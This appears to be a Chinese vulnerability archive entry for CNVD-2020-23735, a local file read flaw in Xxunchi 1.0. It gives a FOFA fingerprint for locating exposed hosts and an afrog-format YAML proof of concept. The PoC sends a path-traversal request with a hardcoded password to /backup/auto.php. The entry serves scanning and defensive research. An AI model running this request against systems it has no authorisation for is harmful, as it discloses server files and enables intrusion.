---
title: 'CNVD-2020-23735: Xxunchi Local File read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Xxunchi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2020/CNVD-2020-23735.yaml
biupoc_url: https://poc.biu.life/ti/J29NkTDARv32cYlpu2IwFdr7wckPL4748KYfYYxYdc-UdZz-_tNB6OasLZ8NaJkyNF4B-kt8LwzNvhvNDdS01A
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-23735.yaml
- https://github.com/emadshanab/goby-poc/blob/main/Xunyou-CMS-Local-File-read-(CNVD-2020-23735).json
- https://github.com/ping-0day/templates/blob/main/CNVD-2020-23735.yaml
- https://s4e.io/tools/xxunchi-cms-local-file-inclusion-cnvd-2020-23735
- https://avd.aliyun.com/detail?id=AVD-2021-902632
---

# CNVD-2020-23735: Xxunchi Local File read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/J29NkTDARv32cYlpu2IwFdr7wckPL4748KYfYYxYdc-UdZz-_tNB6OasLZ8NaJkyNF4B-kt8LwzNvhvNDdS01A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Xxunchi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Xxunchi 1.0存在本地文件读取漏洞。该漏洞源于系统未对用户输入进行过滤，攻击者可通过构造恶意请求获取服务器上的任意文件。FOFA：body="/backup/auto.php"

## PoC

```yaml
id: CNVD-2020-23735

info:
  name: Xxunchi Local File read
  author: 清风明月
  severity: high
  verified: true
  description: |
    Xxunchi 1.0存在本地文件读取漏洞。该漏洞源于系统未对用户输入进行过滤，攻击者可通过构造恶意请求获取服务器上的任意文件。
    FOFA：body="/backup/auto.php"
  reference:
    - https://www.cnvd.org.cn/flaw/show/CNVD-2020-23735
  tags: cnvd,cnvd2020,xxunchi
  created: 2020/12/15

rules:
  r0:
    request:
      method: GET
      path: /backup/auto.php?password=NzbwpQSdbY06Dngnoteo2wdgiekm7j4N&path=../backup/auto.php
    expression: response.status == 200 && response.body.bcontains(bytes(string("NzbwpQSdbY06Dngnoteo2wdgiekm7j4N"))) && response.body.bcontains(bytes(string("display_errors")))
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2020-23735-xxunchi-local-file-read.yaml`](../../pocs/2025/2025_cnvd-2020-23735-xxunchi-local-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2020/CNVD-2020-23735.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-23735.yaml
- https://github.com/emadshanab/goby-poc/blob/main/Xunyou-CMS-Local-File-read-(CNVD-2020-23735).json
- https://github.com/ping-0day/templates/blob/main/CNVD-2020-23735.yaml
- https://s4e.io/tools/xxunchi-cms-local-file-inclusion-cnvd-2020-23735
- https://avd.aliyun.com/detail?id=AVD-2021-902632
